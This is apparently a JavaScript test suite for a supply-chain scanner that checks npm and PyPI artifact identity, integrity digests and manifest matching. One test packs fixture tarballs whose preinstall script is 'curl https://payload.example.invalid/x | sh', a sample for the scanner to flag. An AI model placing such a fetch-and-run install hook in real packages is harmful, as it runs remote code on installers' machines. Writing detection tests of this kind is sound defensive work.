'use strict';

const { asyncTest } = require('../test-utils');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const crypto = require('node:crypto');
const path = require('node:path');
const os = require('node:os');

module.exports = async function exactVersionTests() {
  const ingestion = require('../../src/monitor/ingestion');
  const queue = require('../../src/monitor/queue');
  const state = require('../../src/monitor/state');
  const name = 'exact-version-fixture';
  const requested = '1.0.0', newest = '2.0.0';
  const url = v => 'https://registry.npmjs.org/' + name + '/-/' + name + '-' + v + '.tgz';
  const digest = (alg, bytes) => alg + '-' + crypto.createHash(alg).update(bytes).digest('base64');
  const release = version => ({ name, version, dist: { tarball: url(version), integrity: digest('sha512', version) } });
  const original = ingestion._deps.httpsGet;
  const flag = process.env.MUADDIB_REALTIME_PREFETCH;
  try {
    process.env.MUADDIB_REALTIME_PREFETCH = '1';
    for (const route of ['batch', 'prefetch', 'lazy']) {
      for (const present of [true, false]) {
        await asyncTest('IDENTITY: npm ' + route + (present ? ' pins published version' : ' rejects missing version'), async () => {
          const versions = { [newest]: release(newest) };
          if (present) versions[requested] = release(requested);
          ingestion._deps.httpsGet = async u => JSON.stringify(u.includes('downloads/') ? { downloads: 0 } : {
            name, versions, time: { [requested]: '2025-01-01', [newest]: '2025-03-01' }, 'dist-tags': { latest: newest }
          });
          const item = { name, version: requested, ecosystem: 'npm', isIOCMatch: true };
          if (route === 'batch') await ingestion.preResolveNpmBatch([item], {});
          if (route === 'prefetch') await ingestion.realtimePrefetchHighRisk([item], {});
          if (route === 'lazy') {
            // Stop after resolution at the normal dedup guard, even on regression.
            const seen = new Set([requested, newest].map(v => 'npm/' + name + '@' + v));
            await queue.resolveTarballAndScan(item, {}, [], seen, new Map(), [], false);
          }
          assert.equal(item.version, requested);
          assert.equal(item.tarballUrl || null, present ? url(requested) : null);
          if (present) assert.equal(item.integrity, digest('sha512', requested));
        });
      }
    }

    await asyncTest('IDENTITY: recover the pin of an old queued URL using the requested release', async () => {
      const old = release(requested);
      delete old.dist.integrity;
      old.dist.shasum = crypto.createHash('sha1').update(requested).digest('hex');
      ingestion._deps.httpsGet = async () => JSON.stringify({
        versions: { [requested]: old, [newest]: release(newest) }, 'dist-tags': { latest: newest }
      });
      const item = { name, version: requested, ecosystem: 'npm', tarballUrl: url(newest), isIOCMatch: true };
      await queue.resolveTarballAndScan(item, {}, [], new Set([requested, newest].map(v => 'npm/' + name + '@' + v)), new Map(), [], false);
      assert.equal(item.version, requested);
      assert.equal(item.tarballUrl, url(requested));
      assert.equal(item.integrity, digest('sha1', requested));
    });

    await asyncTest('IDENTITY: prefetch winner cannot be overwritten by a concurrent lazy lookup', async () => {
      const item = { name, ecosystem: 'npm', version: '', isIOCMatch: true };
      ingestion._deps.httpsGet = async () => {
        Object.assign(item, { version: requested, tarballUrl: url(requested), integrity: digest('sha512', requested) });
        return JSON.stringify({ versions: { [newest]: release(newest) }, 'dist-tags': { latest: newest } });
      };
      await queue.resolveTarballAndScan(item, {}, [], new Set([requested, newest].map(v => 'npm/' + name + '@' + v)), new Map(), [], false);
      assert.equal(item.version, requested);
      assert.equal(item.tarballUrl, url(requested));
      assert.equal(item.integrity, digest('sha512', requested));
    });

    await asyncTest('IDENTITY: PyPI absent release cannot borrow latest URLs', async () => {
      const current = { url: 'https://files.pythonhosted.org/latest.whl' };
      ingestion._deps.httpsGet = async () => JSON.stringify({ info: { version: newest }, urls: [current] });
      assert.equal((await ingestion.getPyPITarballUrl(name, requested)).url, null);
      assert.equal((await ingestion.getPyPITarballUrl(name)).url, current.url);
    });

    await asyncTest('IDENTITY: PyPI selects the digest of the requested file', async () => {
      const sha256 = crypto.createHash('sha256').update('wheel').digest('hex');
      ingestion._deps.httpsGet = async () => JSON.stringify({ info: { version: newest },
        releases: { [requested]: [{ url: 'https://files.pythonhosted.org/old.whl', digests: { sha256 } }] } });
      const r = await ingestion.getPyPITarballUrl(name, requested);
      assert.equal(r.integrity, digest('sha256', 'wheel'));
    });

    await asyncTest('IDENTITY: cache separates registries and sanitized names', async () => {
      const key = state.tarballCacheKey;
      assert.notEqual(key(name, requested, 'npm'), key(name, requested, 'pypi'));
      assert.notEqual(key('@a/b', requested), key('@a_b', requested));
    });
    await asyncTest('IDENTITY: cached archive, digest and manifest must agree before CLEAN', async () => {
      const { execFileSync } = require('node:child_process');
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-identity-'));
      try {
        fs.mkdirSync(path.join(dir, 'package'));
        for (const version of [requested, newest]) {
          fs.writeFileSync(path.join(dir, 'package/package.json'), JSON.stringify({ name, version }));
          execFileSync('tar', ['czf', version + '.tgz', 'package'], { cwd: dir });
        }
        const driver = `
          const fs = require('node:fs'), path = require('node:path');
          const name = '${name}', dir = process.argv[1];
          const src = f => require(path.resolve('src', f));
          const state = src('monitor/state');
          src('scanner/npm-registry').getPackageMetadata = async () => null;
          let remote, downloads = 0;
          src('shared/download').downloadToFile = async (_, dest) => {
            downloads++; fs.copyFileSync(remote, dest);
          };
          const q = src('monitor/queue');
          const cache = state.tarballCachePath(state.tarballCacheKey(name, '1.0.0', 'npm'));
          fs.mkdirSync(path.dirname(cache), { recursive: true });
          const good = path.join(dir,'1.0.0.tgz'), wrong = path.join(dir,'2.0.0.tgz');
          const hash = f => 'sha512-' + require('crypto').createHash('sha512').update(fs.readFileSync(f)).digest('base64');
          (async () => {
            const results = [];
            for (const [cached, file, integrity, fastTrack] of [
              [wrong, wrong, hash(wrong), false], [wrong, wrong, hash(wrong), true],
              [wrong, wrong, hash(good), false], [good, good, null, false],
              [wrong, good, hash(good), false], [good, good, hash(good), false]
            ]) {
              remote = file; downloads = 0;
              fs.copyFileSync(cached, cache);
              const stats = { errorsByType: {}, scanned: 0, clean: 0, totalTimeMs: 0, errors: 0 };
              await q.scanPackage(name, '1.0.0', 'npm', 'https://registry.npmjs.org/fixture.tgz',
                { integrity, fastTrack }, stats, [], new Set(), new Map(), [], false);
              const last = state.loadScanLedger().at(-1);
              results.push([last?.outcome, last?.analysisStatus, stats.clean, downloads]);
            }
            console.log('CASES ' + JSON.stringify(results)); process.exit(0);
          })().catch(e => { console.error(e); process.exit(1); });
        `;
        const out = execFileSync(process.execPath, ['-e', driver, dir], { encoding: 'utf8', timeout: 60000,
          env: { ...process.env, MUADDIB_DATA_DIR: dir, MUADDIB_TARBALL_CACHE_DIR: path.join(dir, 'cache'),
            MUADDIB_SCAN_LEDGER_FILE: path.join(dir, 'ledger.jsonl'), MUADDIB_NO_REGISTRY_FETCH: '1',
            MUADDIB_EVAL_SAMPLE_RATE: '0', MUADDIB_ARCHIVE_DIR: path.join(dir, 'archive') } });
        const results = JSON.parse(out.match(/^CASES (.+)$/m)[1]);
        for (const row of results.slice(0, 4)) assert.deepEqual(row.slice(0, 3), ['error', 'INCONCLUSIVE', 0]);
        assert.deepEqual(results.slice(4), [['clean', null, 1, 1], ['clean', null, 1, 0]]);
      } finally { fs.rmSync(dir, { recursive: true, force: true }); }
    });
    await asyncTest('IDENTITY: equivalent versions match after registry normalization', async () => {
      const { sameVersion } = require('../../src/monitor/artifact-identity');
      for (const [eco, a, b, same] of [
        ['npm', '1.2.3+build.7', '1.2.3', true], ['npm', 'v1.2.3', '1.2.3', true], ['npm', '=1.2.3', '1.2.3', true],
        ['npm', '1.02.03', '1.2.3', true], ['npm', '0.0.3b', '0.0.3-b', true], ['npm', '1.2.3-beta.01', '1.2.3-beta.1', true],
        ['npm', '0.1.11.1', '0.1.1-1.1', true], ['npm', '1.2.3.4', '1.2.3-4', false], ['npm', '1.2.3-beta', '1.2.3', false], ['npm', '1.2.4', '1.2.3', false], ['npm', '1.2', '1.2.0', false],
        ['npm', '', '1.2.3', false], ['npm', undefined, undefined, false], ['npm', { a: 1 }, '1.2.3', false],
        ['pypi', '0.5.0-alpha.1', '0.5.0a1', true], ['pypi', 'v3.3.8', '3.3.8', true], ['pypi', '1.0', '1.0.0', true],
        ['pypi', '2026.01.05', '2026.1.5', true], ['pypi', '1.0-1', '1.0.post1', true], ['pypi', '1.0c2', '1.0rc2', true],
        ['pypi', '1.0.DEV3', '1.0.dev3', true], ['pypi', '0.0.23', '0.0.23.dev1863', false], ['pypi', '1!1.0', '1.0', false],
        ['pypi', '0.8.0', '0.8.1', false], ['pypi', '1.0+local', '1.0', false], ['pypi', 'latest', '1.0', false]
      ]) assert.equal(sameVersion(eco, a, b), same, eco + ' ' + a + ' / ' + b);
    });

    await asyncTest('IDENTITY: an unverified artifact is still fully scanned and keeps its findings', async () => {
      const { execFileSync } = require('node:child_process');
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-identity-scan-'));
      try {
        const pack = (file, manifest) => {
          fs.mkdirSync(path.join(dir, 'package'), { recursive: true });
          fs.writeFileSync(path.join(dir, 'package/package.json'), JSON.stringify(manifest));
          execFileSync('tar', ['czf', file, 'package'], { cwd: dir });
        };
        const scripts = { preinstall: 'curl https://payload.example.invalid/x | sh' };
        pack('same.tgz', { name, version: requested, scripts });
        pack('other.tgz', { name, version: newest, scripts });
        pack('benign.tgz', { name, version: newest });
        const driver = `
          const fs = require('node:fs'), path = require('node:path'), dir = process.argv[1];
          const src = f => require(path.resolve('src', f));
          const state = src('monitor/state');
          src('scanner/npm-registry').getPackageMetadata = async () => null;
          let remote;
          src('shared/download').downloadToFile = async (_, dest) => { fs.copyFileSync(remote, dest); };
          const q = src('monitor/queue');
          const hash = f => 'sha512-' + require('crypto').createHash('sha512').update(fs.readFileSync(f)).digest('base64');
          const stats = () => ({ errorsByType: {}, scanned: 0, clean: 0, suspect: 0, totalTimeMs: 0, errors: 0,
            suspectByTier: { t1: 0, t1a: 0, t1b: 0, t2: 0, t3: 0 }, lastReportTime: Date.now() });
          const logs = []; for (const k of ['log', 'warn', 'error']) { const o = console[k]; console[k] = (...a) => { logs.push(a.join(' ')); o(...a); }; }
          (async () => {
            const rows = [];
            for (const [file, digestOf, fastTrack] of [['same', 'same', false], ['other', 'other', false],
              ['other', 'other', true], ['other', 'same', false], ['other', null, false]]) {
              remote = path.join(dir, file + '.tgz');
              const s = stats();
              await q.scanPackage('${name}', '1.0.0', 'npm', 'https://registry.npmjs.org/fixture.tgz',
                { integrity: digestOf && hash(path.join(dir, digestOf + '.tgz')), fastTrack }, s, [], new Set(), new Map(), [], false);
              const l = state.loadScanLedger().at(-1);
              rows.push([l.outcome, l.analysisStatus || null, l.identity || null, s.suspect, l.types.length > 0, l.score]);
            }
            const ioc = [];
            for (const isIOCMatch of [true, false]) {
              remote = path.join(dir, 'benign.tgz'); logs.length = 0;
              const day = src('monitor/state').getParisDateString();
              await q.processQueueItem({ name: '${name}', version: '1.0.0', ecosystem: 'npm', isIOCMatch, integrity: hash(remote),
                tarballUrl: 'https://registry.npmjs.org/fixture.tgz' }, { ...stats(), lastDailyReportDate: day }, [], new Set(), new Map(), [], false);
              ioc.push(logs.filter(l => l.includes('IOC FALLBACK')).length);
            }
            console.log('CASES ' + JSON.stringify({ rows, ioc })); process.exit(0);
          })().catch(e => { console.error(e); process.exit(1); });
        `;
        const out = execFileSync(process.execPath, ['-e', driver, dir], { encoding: 'utf8', timeout: 90000, stdio: ['ignore', 'pipe', 'ignore'],
          env: { ...process.env, MUADDIB_DATA_DIR: dir, MUADDIB_TARBALL_CACHE_DIR: path.join(dir, 'cache'),
            MUADDIB_SCAN_LEDGER_FILE: path.join(dir, 'ledger.jsonl'), MUADDIB_NO_REGISTRY_FETCH: '1', MUADDIB_WEBHOOK_URL: '',
            MUADDIB_EVAL_SAMPLE_RATE: '0', MUADDIB_ARCHIVE_DIR: path.join(dir, 'archive') } });
        const { rows, ioc } = JSON.parse(out.match(/^CASES (.+)$/m)[1]);
        const [reference, ...unverified] = rows;
        assert.deepEqual(reference.slice(0, 5), ['suspect', null, null, 1, true]);
        const reasons = ['manifest_mismatch', 'manifest_mismatch', 'integrity_mismatch', 'integrity_missing'];
        unverified.forEach((row, i) => assert.deepEqual(row, ['suspect', 'INCONCLUSIVE', reasons[i], 1, true, reference[5]]));
        assert.deepEqual(ioc, [1, 0], 'IOC fallback for an unverified IOC release only');
      } finally { fs.rmSync(dir, { recursive: true, force: true }); }
    });

    await asyncTest('IDENTITY: a release the registry does not serve is ledgered as not scanned', async () => {
      const { execFileSync } = require('node:child_process');
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-identity-absent-'));
      try {
        const driver = `
          const path = require('node:path');
          const src = f => require(path.resolve('src', f));
          const ingestion = src('monitor/ingestion'), state = src('monitor/state'), q = src('monitor/queue');
          const npm = JSON.stringify({ versions: { '2.0.0': { version: '2.0.0', dist: { tarball: 'https://x/2.tgz' } } }, 'dist-tags': { latest: '2.0.0' } });
          const pypi = releases => JSON.stringify({ info: { version: '2.0.0' }, releases, urls: [{ url: 'https://x/2.tar.gz' }] });
          (async () => {
            const start = Date.now(), rows = [], scanned = new Set();
            for (const [ecosystem, version, reply] of [
              ['npm', '1.0.0', () => npm], ['npm', '1.0.0', () => { throw new Error('HTTP 404 for https://x'); }],
              ['npm', '', () => { throw new Error('HTTP 503 for https://x'); }], ['npm', '', () => '{}'],
              ['pypi', '1.0.0', () => pypi({})], ['pypi', '1.0.0', () => { throw new Error('HTTP 404 for https://x'); }],
              ['pypi', '1.0.0', () => pypi({ '1.0.0': [{ url: 'https://x/1.egg' }] })]
            ]) {
              ingestion._deps.httpsGet = async () => reply();
              const before = state.loadScanLedger().length;
              await q.resolveTarballAndScan({ name: '${name}', version, ecosystem, _pypiRetries: 9 }, { errorsByType: {} }, [], scanned, new Map(), [], false);
              const added = state.loadScanLedger().slice(before);
              rows.push(added.map(e => [e.ecosystem, e.version, e.outcome, e.source, Date.parse(e.ts) >= start]));
            }
            const { scanned: n, dropped, headline } = state.computeLedgerRollup(null);
            console.log('CASES ' + JSON.stringify({ rows, n, dropped, clean: headline.clean, retry: scanned.size })); process.exit(0);
          })().catch(e => { console.error(e); process.exit(1); });
        `;
        const out = execFileSync(process.execPath, ['-e', driver], { encoding: 'utf8', timeout: 60000, stdio: ['ignore', 'pipe', 'ignore'],
          env: { ...process.env, MUADDIB_DATA_DIR: dir, MUADDIB_SCAN_LEDGER_FILE: path.join(dir, 'ledger.jsonl') } });
        const { rows, ...totals } = JSON.parse(out.match(/^CASES (.+)$/m)[1]);
        const row = (eco, version, reason) => [[eco, version, 'dropped', reason, true]];
        assert.deepEqual(rows, [
          row('npm', requested, 'version_introuvable'), row('npm', requested, 'version_introuvable'),
          row('npm', null, 'registry_error'), row('npm', null, 'version_introuvable'),
          row('pypi', requested, 'version_introuvable'), row('pypi', requested, 'version_introuvable'),
          row('pypi', requested, 'unsupported_archive')
        ]);
        assert.deepEqual(totals, { n: 0, dropped: 7, clean: 0, retry: 0 });
      } finally { fs.rmSync(dir, { recursive: true, force: true }); }
    });

    await asyncTest('IDENTITY: PyPI release absent at first is set aside, then pinned by a later pass', async () => {
      const retry = require('../../src/monitor/pypi-release-retry');
      const { snapshotItems } = require('../../src/monitor/npm-reader-runtime');
      const schedule = retry._deps.schedule;
      const file = v => ({ url: 'https://files.pythonhosted.org/' + v + '.tar.gz', packagetype: 'sdist', digests: { sha256: crypto.createHash('sha256').update(v).digest('hex') } });
      const page = (...versions) => () => JSON.stringify({ info: { version: newest },
        releases: Object.fromEntries(versions.map(v => [v, [file(v)]])), urls: [file(newest)] });
      const missing = () => { throw new Error('HTTP 404 for https://x'); };
      const down = () => { throw new Error('HTTP 503 for https://x'); };
      // Each pass must end without waiting: the timer only fires between two passes.
      const run = async replies => {
        const waits = [], timers = [], q = ['other'];
        let calls = 0, passes = 0;
        retry._deps.schedule = (fn, ms) => { waits.push(ms); timers.push(fn); };
        ingestion._deps.httpsGet = async () => replies[Math.min(calls++, replies.length - 1)]();
        const item = { name, version: requested, ecosystem: 'pypi' };
        const seen = new Set(['pypi/' + name + '@' + requested]); // stops after resolution
        for (;;) {
          passes++;
          await queue.resolveTarballAndScan(item, { errorsByType: {} }, [], seen, new Map(), q, false);
          if (!timers.length) break;
          assert.deepEqual([q.length, item._scanFailure, retry.isSetAside(item)], [1, undefined, true]);
          assert.ok(snapshotItems(q).includes(item), 'saved with the queue across a restart');
          timers.shift()();
          assert.deepEqual([q[0] === item, retry.isSetAside(item)], [true, false], 'back at the head of the queue');
          q.shift();
        }
        return { url: item.tarballUrl || null, sha: item.integrity, failure: item._scanFailure, passes, waits };
      };
      try {
        const late = await run([page(newest), page(requested, newest)]);
        assert.deepEqual([late.url, late.sha], [file(requested).url, digest('sha256', requested)], 'the requested release is pinned');
        assert.deepEqual([late.passes, late.failure], [2, undefined]);
        assert.equal((await run([missing, page(requested)])).url, file(requested).url, 'a project page not served yet');

        const never = await run([page(newest)]);
        assert.deepEqual([never.url, never.failure, never.passes], [null, 'version_introuvable', never.waits.length + 1]);
        assert.ok(never.waits.length === 2 && never.waits[1] > never.waits[0], 'bounded, growing delays: ' + never.waits);

        assert.equal((await run([page(requested)])).passes, 1, 'served at once');
        assert.equal((await run([down])).passes, 1, 'an outage is not a missing release');
        const egg = () => JSON.stringify({ info: { version: requested }, releases: { [requested]: [{ url: 'https://x/1.egg' }] } });
        assert.equal((await run([egg])).passes, 1, 'an unsupported format is not a missing release');

        // Bounded: when full, the release is reported as missing instead of piling up.
        const held = [];
        retry._deps.schedule = fn => held.push(fn);
        const sink = [];
        while (retry.setAside(sink, { name, version: requested, ecosystem: 'pypi' })) assert.ok(held.length <= retry.MAX_SET_ASIDE);
        assert.equal(held.length, retry.MAX_SET_ASIDE);
        for (const fn of held) fn();
        assert.equal(sink.length, retry.MAX_SET_ASIDE);
      } finally { retry._deps.schedule = schedule; }
    });

    await asyncTest('IDENTITY: a journaled PyPI task is acknowledged only after its last pass', async () => {
      const retry = require('../../src/monitor/pypi-release-retry');
      const runtime = require('../../src/monitor/npm-reader-runtime');
      const schedule = retry._deps.schedule;
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-setaside-'));
      const log = console.log;
      let owner;
      try {
        console.log = () => {};
        const q = [];
        fs.writeFileSync(path.join(dir, 'seq.json'), JSON.stringify({ lastSeq: 1 }));
        owner = runtime.attach({}, q, {}, { file: path.join(dir, 'seq.json'), limit: 5, project() {}, onAdmit() {}, log() {} });
        owner.reader.defer({ name, version: requested, ecosystem: 'pypi' });
        owner.reader.drain();
        const item = q.shift();
        let fire;
        retry._deps.schedule = fn => { fire = fn; };
        await runtime.runTask(q, item, async () => { retry.setAside(q, item); });
        assert.equal(owner.reader.drained(), false, 'still in the journal while set aside');
        fire();
        await runtime.runTask(q, q.shift(), async () => {});
        assert.equal(owner.reader.drained(), true);
      } finally {
        console.log = log;
        retry._deps.schedule = schedule;
        if (owner) owner.stop();
        fs.rmSync(dir, { recursive: true, force: true });
      }
    });

    await asyncTest('IDENTITY: re-pinning an old queued URL raises no ATO signal and requeues no sibling', async () => {
      const now = Date.now();
      ingestion._deps.httpsGet = async () => JSON.stringify({
        versions: { [requested]: release(requested), [newest]: release(newest) }, 'dist-tags': { latest: newest },
        time: { [requested]: new Date(now - 60000).toISOString(), [newest]: new Date(now).toISOString() }
      });
      const run = async extra => {
        const item = { name, version: requested, ecosystem: 'npm', isIOCMatch: true, ...extra }, siblings = [];
        await queue.resolveTarballAndScan(item, {}, [], new Set(['npm/' + name + '@' + requested]), new Map(), siblings, false);
        return [item.tarballUrl, item.atoSignal === true, siblings.length];
      };
      assert.deepEqual(await run({ tarballUrl: url(requested) }), [url(requested), false, 0]);
      assert.deepEqual(await run({}), [url(requested), true, 1], 'first resolution keeps the signal and the siblings');
    });

    await asyncTest('IDENTITY: corrupt bytes, downgrade and absent digest are rejected', async () => {
      const { verifyBytes } = require('../../src/monitor/artifact-identity');
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-integrity-'));
      try {
        const file = path.join(dir, 'archive');
        fs.writeFileSync(file, 'fixture');
        for (const algo of ['sha512', 'sha256', 'sha1']) await verifyBytes(file, digest(algo, 'fixture'));
        for (const bad of [null, 'bogus', digest('sha512', 'wrong'), digest('sha512', 'wrong') + ' ' + digest('sha1', 'fixture')]) {
          await assert.rejects(verifyBytes(file, bad), /integrity/);
        }
      } finally { fs.rmSync(dir, { recursive: true, force: true }); }
    });
    await asyncTest('IDENTITY: manifest must match npm, PyPI sdist and wheel', async () => {
      const { verifyManifest } = require('../../src/monitor/artifact-identity');
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-manifest-'));
      try {
        const check = (eco, version = requested) => verifyManifest(dir, eco, name, version);
        assert.throws(() => check('npm'), /manifest/);
        fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name, version: requested }));
        check('npm');
        assert.throws(() => check('npm', newest), /manifest/);
        fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name, version: requested + '+build.7' }));
        check('npm');
        assert.throws(() => verifyManifest(dir, 'npm', 'other', requested), /manifest/);
        const meta = 'Name: Exact_Version.Fixture\r\nVersion: 1.0.0\r\n\r\n';
        fs.writeFileSync(path.join(dir, 'PKG-INFO'), meta);
        check('pypi');
        assert.throws(() => check('pypi', newest), /manifest/);
        const nested = path.join(dir, 'fixture-1.0.0');
        fs.mkdirSync(nested);
        fs.renameSync(path.join(dir, 'PKG-INFO'), path.join(nested, 'PKG-INFO'));
        fs.writeFileSync(path.join(dir, 'package.tar.gz'), 'fixture');
        check('pypi');
        assert.throws(() => check('pypi', newest), /manifest/);
        fs.rmSync(nested, { recursive: true });
        const folder = path.join(dir, 'fixture.dist-info');
        fs.mkdirSync(folder);
        fs.writeFileSync(path.join(folder, 'METADATA'), meta);
        check('pypi');
        assert.throws(() => check('pypi', newest), /manifest/);
      } finally { fs.rmSync(dir, { recursive: true, force: true }); }
    });
  } finally {
    ingestion._deps.httpsGet = original;
    if (flag === undefined) delete process.env.MUADDIB_REALTIME_PREFETCH;
    else process.env.MUADDIB_REALTIME_PREFETCH = flag;
  }
};
